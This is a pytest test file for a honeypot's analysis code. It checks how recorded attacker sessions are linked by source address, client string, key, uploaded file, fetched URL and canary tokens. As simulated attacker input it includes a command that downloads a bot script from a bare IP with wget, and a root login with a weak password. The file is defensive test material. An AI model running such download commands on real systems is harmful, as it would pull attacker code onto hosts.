from datetime import timedelta

import pytest

from honeypot.analysis.activity import summarize_sessions
from honeypot.analysis.correlation import Group, Limits, correlate
from honeypot.telemetry.events import EventType, Transport
from tests.activity import ATTACKER, OTHER, Recorded, events_of

SHA = "a" * 64
HOUR = 3600.0


def _groups(*sessions: Recorded, limits: Limits | None = None) -> list[Group]:
    return correlate(summarize_sessions(events_of(*sessions)), limits)


def _names(groups: list[Group]) -> set[frozenset[str]]:
    return {frozenset(item.session_id for item in group.sessions) for group in groups}


def test_a_single_session_has_no_links() -> None:
    (group,) = _groups(Recorded())
    assert group.links == ()
    assert group.confidence is None


def test_an_address_alone_links_nothing() -> None:
    first, second = Recorded(), Recorded(after=HOUR)
    assert _names(_groups(first, second)) == {frozenset({first.id}), frozenset({second.id})}


def test_one_visit_to_several_services_is_linked_with_low_confidence() -> None:
    first, second = Recorded(), Recorded("http", after=60)
    (group,) = _groups(first, second)
    assert group.confidence == "low"
    assert group.links[0].reasons == [f"came from {ATTACKER} within a short time"]


def test_a_long_session_keeps_a_visit_together() -> None:
    long, short, last = Recorded(), Recorded(after=10), Recorded(after=1000)
    long.time += timedelta(seconds=900)
    long.command("exit")
    assert len(_groups(long, short, last)) == 1


@pytest.mark.parametrize(("gap", "linked"), [(HOUR, True), (23 * HOUR, True), (25 * HOUR, False)])
def test_the_same_client_links_sessions_of_one_source(gap: float, linked: bool) -> None:
    first = Recorded().client("SSH-2.0-Go")
    second = Recorded(after=gap).client("SSH-2.0-Go")
    groups = _groups(first, second)
    assert (len(groups) == 1) is linked
    if linked:
        assert groups[0].confidence == "medium"


def test_the_same_client_links_no_two_sources() -> None:
    first = Recorded().client("SSH-2.0-Go")
    second = Recorded(source=OTHER).client("SSH-2.0-Go")
    assert len(_groups(first, second)) == 2


def test_the_same_password_links_no_two_sources() -> None:
    sessions = [Recorded(source=source).login("root", "123456") for source in (ATTACKER, OTHER)]
    assert len(_groups(*sessions)) == 2


@pytest.mark.parametrize(
    ("what", "confidence"), [("key", "high"), ("file", "medium"), ("url", "medium")]
)
def test_what_few_others_have_links_sources(what: str, confidence: str) -> None:
    sessions = [Recorded(), Recorded(source=OTHER, after=HOUR)]
    for session in sessions:
        if what == "key":
            session.login("root", None, method="publickey", key_fingerprint="SHA256:abc")
        elif what == "file":
            session.upload(SHA)
        else:
            session.command("wget http://45.0.0.1/bot.sh")
    (group,) = _groups(*sessions)
    assert group.confidence == confidence


@pytest.mark.parametrize(
    "command", ["ping -c 1 8.8.8.8", "curl http://ifconfig.me/", "wget https://github.com"]
)
def test_common_hosts_link_no_sources(command: str) -> None:
    sessions = [Recorded(source=source).command(command) for source in (ATTACKER, OTHER)]
    assert len(_groups(*sessions)) == 2


def test_a_file_on_a_common_host_links_sources() -> None:
    command = "wget https://github.com/someone/tool/raw/x.sh"
    sessions = [Recorded(source=source).command(command) for source in (ATTACKER, OTHER)]
    assert len(_groups(*sessions)) == 1


def test_an_empty_file_links_nothing() -> None:
    sessions = [Recorded(source=source).upload(SHA, size=0) for source in (ATTACKER, OTHER)]
    assert len(_groups(*sessions)) == 2


def test_a_widespread_value_links_no_sources_and_is_reported() -> None:
    sessions = [Recorded(source=f"198.51.100.{n}").upload(SHA) for n in range(1, 5)]
    groups = _groups(*sessions, limits=Limits(max_shared_sources=3))
    assert len(groups) == 4
    assert groups[0].common == (f"4 sources delivered the file {SHA[:16]}",)
    assert len(_groups(*sessions, limits=Limits(max_shared_sources=4))) == 1


def test_a_widespread_value_still_links_sessions_of_one_source() -> None:
    sessions = [Recorded(source=f"198.51.100.{n}").upload(SHA) for n in range(1, 5)]
    again = Recorded(source="198.51.100.1", after=HOUR).upload(SHA)
    groups = _groups(*sessions, again, limits=Limits(max_shared_sources=3))
    assert frozenset({sessions[0].id, again.id}) in _names(groups)


def test_a_token_links_its_use_to_the_visit_that_got_it() -> None:
    unrelated = Recorded("cloud-metadata", source="198.51.100.77")
    visit = Recorded("cloud-metadata")
    use = Recorded("s3", source=OTHER, after=HOUR)
    use.canary("metadata-aws-key", issued_by="cloud-metadata", issued_to=ATTACKER)
    groups = _groups(unrelated, visit, use)
    assert _names(groups) == {frozenset({unrelated.id}), frozenset({visit.id, use.id})}
    group = next(group for group in groups if len(group.sessions) == 2)
    assert group.confidence == "high"
    assert group.links[0].reasons == [
        f"used the token metadata-aws-key that cloud-metadata gave to {ATTACKER}"
    ]


def test_a_token_is_not_linked_to_a_later_visit() -> None:
    use = Recorded("s3", source=OTHER)
    use.canary("metadata-aws-key", issued_by="cloud-metadata", issued_to=ATTACKER)
    visit = Recorded("cloud-metadata", after=HOUR)
    assert len(_groups(use, visit)) == 2


def test_addresses_over_udp_are_never_sure() -> None:
    sessions = [
        Recorded("dns", after=after, transport=Transport.UDP).client("tool")
        for after in (0.0, HOUR)
    ]
    (group,) = _groups(*sessions)
    assert group.confidence == "low"


def test_the_weakest_needed_link_decides_the_confidence() -> None:
    first = Recorded().upload(SHA)
    second = Recorded(after=60).upload(SHA)
    third = Recorded("http", after=120)
    (group,) = _groups(first, second, third)
    assert [link.confidence for link in group.links] == ["high", "low"]
    assert group.confidence == "low"


def test_events_without_a_session_are_ignored() -> None:
    session = Recorded()
    loose = session.events[0].model_copy(update={"session_id": None})
    assert len(summarize_sessions([*session.events, loose])) == 1


def test_many_sessions_of_one_source_are_joined() -> None:
    sessions = [Recorded(after=index * 60.0) for index in range(500)]
    (group,) = _groups(*sessions)
    assert len(group.sessions) == 500
    assert len(group.links) == 499


def test_a_rejected_login_type_is_no_shared_login() -> None:
    first = Recorded().login("", None, method="anonymous")
    second = Recorded(after=HOUR).login("", None, method="anonymous")
    assert len(_groups(first, second)) == 2
    assert first.events[1].type is EventType.AUTHENTICATION_ATTEMPT
